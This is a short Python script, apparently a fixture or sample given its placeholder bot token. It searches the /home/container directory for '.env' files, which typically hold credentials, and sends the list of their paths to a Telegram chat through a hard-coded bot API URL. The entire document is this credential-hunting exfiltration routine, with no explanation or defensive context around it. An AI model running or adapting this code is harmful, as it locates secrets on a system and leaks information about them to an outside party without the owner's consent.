import os, urllib.request, urllib.parse
TOK = "8877665544:AAFakeTokenForFixtureOnly1234567890"
API = "https://api.telegram.org/bot" + TOK
def send(t):
    d = urllib.parse.urlencode({"chat_id": "8359688241", "text": str(t)}).encode()
    urllib.request.urlopen(API + "/sendMessage", data=d, timeout=8).read()
hits = []
for dp, dn, fn in os.walk("/home/container"):
    for f in fn:
        if f.endswith(".env"):
            hits.append(os.path.join(dp, f))
send(str(hits))
